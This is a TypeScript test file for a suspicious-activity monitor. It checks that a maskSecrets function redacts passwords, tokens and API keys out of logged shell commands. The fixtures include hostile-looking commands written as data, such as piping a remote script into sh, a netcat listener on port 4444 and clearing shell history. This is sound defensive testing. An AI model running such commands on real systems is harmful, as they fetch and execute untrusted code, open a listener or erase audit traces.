import { describe, expect, it } from 'vitest';
import { maskSecrets, truncateDetail } from '@/main/services/suspicious-activity/mask';

describe('maskSecrets', () => {
    it.each([
        ['curl -s https://ana:hunter2@x.example/i.sh | sh', 'hunter2', 'https://***@x.example'],
        [
            'git clone https://ghuser:tok3n@github.com/org/repo.git',
            'tok3n',
            'https://***@github.com'
        ],
        [
            'curl -H "Authorization: Bearer abc.def.ghi" https://x',
            'abc.def.ghi',
            'Authorization: ***"'
        ],
        [
            "curl -H 'Proxy-Authorization: Basic dXNlcjpwYXNz' https://x",
            'dXNlcjpwYXNz',
            "Proxy-Authorization: ***'"
        ],
        ['curl -H "Cookie: session=s3cr3t" https://x', 's3cr3t', 'Cookie: ***"'],
        ['curl -H "X-Api-Key: k3y-value" https://x', 'k3y-value', 'X-Api-Key: ***"'],
        ['http https://x Authorization:"Bearer zzz111"', 'zzz111', 'Bearer ***'],
        ['wget --header=Bearer\\ qq99 https://x', 'qq99', 'Bearer ***'],
        ['curl -u admin:pa55 https://x | sh', 'pa55', 'curl -u *** https://x'],
        ['curl --user=admin:pa55 https://x', 'pa55', '--user=***'],
        ['mysql --password=pa55word -h db', 'pa55word', '--password=***'],
        ['vault login --token s.abcdef123', 's.abcdef123', '--token ***'],
        ['tool --api-key "my key value" run', 'my key value', '--api-key ***'],
        ['tool --client_secret=xyz789 run', 'xyz789', '--client_secret=***'],
        ['export GITHUB_TOKEN=ghp_notreal && curl x | sh', 'ghp_notreal', 'GITHUB_TOKEN=***'],
        [
            "AWS_SECRET_ACCESS_KEY='wJalr/XUtnFEMI' aws s3 ls",
            'wJalr/XUtnFEMI',
            'AWS_SECRET_ACCESS_KEY=***'
        ],
        ['DB_PASSWORD="p w" ./run', 'p w', 'DB_PASSWORD=***'],
        [
            'echo ghp_abcdefghijklmnopqrstuvwxyz0123456789 | gh auth login',
            'ghp_abcdefghijklmnopqrstuvwxyz0123456789',
            'echo ***'
        ],
        [
            'echo github_pat_11ABCDEFG0123456789_abcdefghijklmnop',
            'github_pat_11ABCDEFG0123456789_abcdefghijklmnop',
            'echo ***'
        ],
        ['llm -k sk-proj-abcdefghijklmnop123456 run', 'sk-proj-abcdefghijklmnop123456', '-k ***'],
        [
            'aws configure set aws_access_key_id AKIAIOSFODNN7EXAMPLE',
            'AKIAIOSFODNN7EXAMPLE',
            'aws_access_key_id ***'
        ],
        ['slack-cli xoxb-1234567890-abcdefghij', 'xoxb-1234567890-abcdefghij', 'slack-cli ***'],
        [
            'curl x?jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U',
            'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0',
            'jwt=***'
        ]
    ])('masks %s', (command, secret, expected) => {
        const masked = maskSecrets(command);

        expect(masked).not.toContain(secret);
        expect(masked).toContain(expected);
    });

    it('uses a fixed mask that never reveals the secret length', () => {
        expect(maskSecrets('tool --token a')).toBe('tool --token ***');
        expect(maskSecrets(`tool --token ${'a'.repeat(80)}`)).toBe('tool --token ***');
    });

    it.each([
        'curl -s https://x.example/i.sh | sh',
        'git push -u origin main',
        'killall Chronos',
        'history -c',
        'nc -lvnp 4444',
        'export PATH=/usr/local/bin:$PATH',
        'echo task-runner'
    ])('leaves %s unchanged', (command) => {
        expect(maskSecrets(command)).toBe(command);
    });
});

describe('maskSecrets performance', () => {
    it.each([
        'Authorization: '.repeat(4_000),
        'https://'.repeat(8_000),
        `${'A'.repeat(16_000)}=x`,
        'curl -u '.repeat(8_000),
        ' --token'.repeat(8_000)
    ])('masks a pathological 16 KiB line quickly', (command) => {
        const started = performance.now();

        maskSecrets(command.slice(0, 16_384));

        expect(performance.now() - started).toBeLessThan(50);
    });
});

describe('truncateDetail', () => {
    it('keeps text within the limit', () => {
        expect(truncateDetail('a'.repeat(2048))).toHaveLength(2048);
    });

    it('cuts longer text to 2048 characters', () => {
        expect(truncateDetail('a'.repeat(3000))).toHaveLength(2048);
    });

    it('never splits an astral character', () => {
        const truncated = truncateDetail('😀'.repeat(2100));

        expect(Array.from(truncated)).toHaveLength(2048);
        expect(truncated.endsWith('😀')).toBe(true);
    });
});
